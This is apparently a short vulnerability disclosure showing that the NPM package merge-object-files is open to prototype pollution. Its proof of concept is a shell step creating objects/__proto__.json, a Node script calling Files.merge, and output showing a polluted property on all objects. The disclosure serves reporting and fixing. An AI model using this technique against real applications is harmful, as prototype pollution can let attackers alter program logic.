The NPM package [merge-object-files](https://www.npmjs.com/package/merge-object-files) is vulnerable to prototype pollution.

<br/>
<br/>

## PoC

<br/>

**Step 1**
```sh
mkdir objects
touch objects/__proto__.json
echo '{"polluted": "polluted"}' > objects/__proto__.json
```

<br/>

**Step 2**
```js
const Files = require('merge-object-files');
const Path = require('path');

console.log('before prototype pollution: polluted:', {}.polluted)
Files.merge(Path.resolve(__dirname, 'objects'), ['json', 'js'])
.then((merged) => {
    console.log('After prototype pollution: polluted:', {}.polluted)
})
.catch((error) => {
    console.error(error.stack);
});
```

<br/>

**Step 3**
```sh
node poc.js

before prototype pollution: polluted: undefined
After prototype pollution: polluted: polluted
```
